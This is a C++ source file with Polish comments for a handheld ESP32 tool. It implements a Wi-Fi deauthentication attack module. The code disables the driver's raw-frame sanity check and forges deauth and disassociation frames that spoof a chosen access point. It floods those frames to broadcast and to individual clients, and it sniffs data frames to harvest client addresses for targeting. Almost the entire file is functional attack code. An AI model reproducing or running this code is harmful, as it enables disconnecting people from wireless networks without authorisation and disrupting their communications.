#include "modules/wifi/Deauth.h"

#include <WiFi.h>
#include <esp_wifi.h>

#include "boruta_config.h"
#include "core/ModuleManager.h"
#include "ui/Theme.h"
#include "ui/Ui.h"
#include "core/i18n.h"

// Override kontroli "surowych" ramek w stosie WiFi — pozwala na esp_wifi_80211_tx
// ramek, których normalnie sterownik by nie przepuścił (znany mechanizm na ESP32).
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

namespace boruta {

// Szablon ramki deauth (26 B). Adresy i reason uzupełniane w locie.
static uint8_t kDeauth[26] = {
  0xC0, 0x00,                          // FC: mgmt / deauth
  0x00, 0x00,                          // duration
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,  // addr1 dest (broadcast)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // addr2 src  (AP)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // addr3 bssid(AP)
  0x00, 0x00,                          // seq
  0x07, 0x00                           // reason = 7 (class-3 frame from nonassoc STA)
};

static void sendDeauth(const uint8_t* bssid, const uint8_t* dest, bool disassoc) {
  memcpy(kDeauth + 4, dest, 6);        // addr1
  memcpy(kDeauth + 10, bssid, 6);      // addr2
  memcpy(kDeauth + 16, bssid, 6);      // addr3
  kDeauth[0] = disassoc ? 0xA0 : 0xC0; // subtype
  esp_wifi_80211_tx(WIFI_IF_STA, kDeauth, sizeof(kDeauth), false);
}

// --- Live-sniffer klientów ---------------------------------------------------
// Promiscuous nasłuchuje ramek DATA na bieżącym kanale i wyłuskuje pary (STA,AP).
// Callback (kontekst taska WiFi) tylko WRZUCA do ringu (bez heapu); drenaż do
// TargetStore robi tick() w tasku głównym. Dzięki temu celowany deauth łapie też
// klientów, których nie zebrał wcześniej Survey/Clients. UI bez zmian.
namespace {
portMUX_TYPE g_snMux = portMUX_INITIALIZER_UNLOCKED;
struct SnSta { uint8_t mac[6]; uint8_t ap[6]; int8_t rssi; };
constexpr int kSnRing = 24;
SnSta g_sn[kSnRing];
volatile int g_snHead = 0, g_snTail = 0;

void deauthSnifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  auto* pk = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* p = pk->payload;
  int len = pk->rx_ctrl.sig_len;
  if (len < 24) return;
  uint8_t b1 = p[1];
  bool toDS = b1 & 0x01, fromDS = b1 & 0x02;
  const uint8_t* a1 = p + 4; const uint8_t* a2 = p + 10;
  const uint8_t *ap, *sta;
  if (toDS && !fromDS)      { ap = a1; sta = a2; }   // STA->AP
  else if (!toDS && fromDS) { ap = a2; sta = a1; }   // AP->STA
  else return;                                        // WDS/ad-hoc — pomijamy
  if (sta[0] & 0x01) return;                          // multicast/broadcast STA
  portENTER_CRITICAL(&g_snMux);
  int nxt = (g_snHead + 1) % kSnRing;
  if (nxt != g_snTail) {
    memcpy(g_sn[g_snHead].mac, sta, 6);
    memcpy(g_sn[g_snHead].ap, ap, 6);
    g_sn[g_snHead].rssi = pk->rx_ctrl.rssi;
    g_snHead = nxt;
  }
  portEXIT_CRITICAL(&g_snMux);
}
}  // namespace

void Deauth::onEnter() {
  // Migawka zaznaczonych AP.
  targets_.clear();
  for (auto& a : TargetStore::instance().aps())
    if (a.selected) targets_.push_back(a);

  WiFi.mode(WIFI_MODE_STA);
  esp_wifi_start();
  esp_wifi_set_promiscuous(true);      // pozwala dowolnie ustawiać kanał
  // Live-sniffer klientów (ramki DATA) -> TargetStore, dla celowanego deauthu.
  portENTER_CRITICAL(&g_snMux); g_snHead = g_snTail = 0; portEXIT_CRITICAL(&g_snMux);
  wifi_promiscuous_filter_t filt = {}; filt.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&deauthSnifferCb);
  running_ = !targets_.empty();
  sent_ = 0;
  cursor_ = 0;
}

void Deauth::onExit() {
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  esp_wifi_set_promiscuous(false);
}

void Deauth::tick(uint32_t now) {
  // Drenaż zaobserwowanych stacji do TargetStore (alokacje w tasku głównym, nie w cb).
  // Istniejąca pętla celowanego deauthu (niżej) automatycznie je podejmie.
  for (;;) {
    SnSta s; bool have = false;
    portENTER_CRITICAL(&g_snMux);
    if (g_snTail != g_snHead) { s = g_sn[g_snTail]; g_snTail = (g_snTail + 1) % kSnRing; have = true; }
    portEXIT_CRITICAL(&g_snMux);
    if (!have) break;
    TargetStore::instance().upsertStation(s.mac, s.ap, s.rssi);
  }

  if (running_ && !targets_.empty()) {
    const TargetAP& ap = targets_[cursor_];
    esp_wifi_set_channel(ap.channel > 0 ? ap.channel : 1, WIFI_SECOND_CHAN_NONE);

    static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    for (int i = 0; i < 4; ++i) {           // mała seria na turę
      sendDeauth(ap.bssid, bcast, false);
      sendDeauth(ap.bssid, bcast, true);
      sent_ += 2;
    }
    // Dodatkowo celowanie w znane stacje tego AP.
    for (auto& s : TargetStore::instance().stations()) {
      if (memcmp(s.ap_bssid, ap.bssid, 6) == 0) {
        sendDeauth(ap.bssid, s.mac, false);
        ++sent_;
      }
    }
    cursor_ = (cursor_ + 1) % targets_.size();
  }
  if (now - lastDraw_ > 300) { lastDraw_ = now; if (mgr_) mgr_->invalidate(); }
}

void Deauth::handleKey(const InputEvent& ev) {
  if (ev.key == Key::Back) { if (mgr_) mgr_->pop(); return; }
  if (ev.key == Key::Select || (ev.key == Key::Char && ev.ch == ' ')) {
    running_ = !running_ && !targets_.empty();   // start/stop
    if (mgr_) mgr_->invalidate();
  }
}

void Deauth::draw(M5GFX& g) {
  auto& hal = Hal::instance();
  ui::drawStatusBar(g, "WiFi / Deauth", hal.sdReady(), hal.batteryLevel(), hal.isCharging());

  const int top = theme::STATUS_H + 2;
  // Anty-migotanie: bez pełnego fillRect — rysujemy w miejscu (opaque + padding).
  g.setTextSize(1);
  g.setTextDatum(top_left);

  if (targets_.empty()) {
    ui::drawAuto(g, tr("Brak zaznaczonych celow.   "), 6, top + 6, theme::WARN);
    ui::drawAuto(g, tr("Wroc i zaznacz AP spacja.  "), 6, top + 22, theme::DIM);
    ui::drawFooter(g, "` wstecz");
    return;
  }

  int y = top;
  ui::drawStatusWord(g, y, running_ ? "NADAJE" : "zatrzymane",
                     running_ ? theme::DANGER : theme::DIM); y += 14;
  ui::drawField(g, y, "Cele",  String((int)targets_.size())); y += 12;
  ui::drawField(g, y, "Ramki", String((int)sent_)); y += 12;
  ui::drawField(g, y, "Kanal", String(targets_[cursor_].channel), theme::DIM); y += 14;

  g.setTextColor(theme::WARN, theme::BG);

  ui::drawFooter(g, "OK/spacja start-stop  ` wstecz");
}

}  // namespace boruta
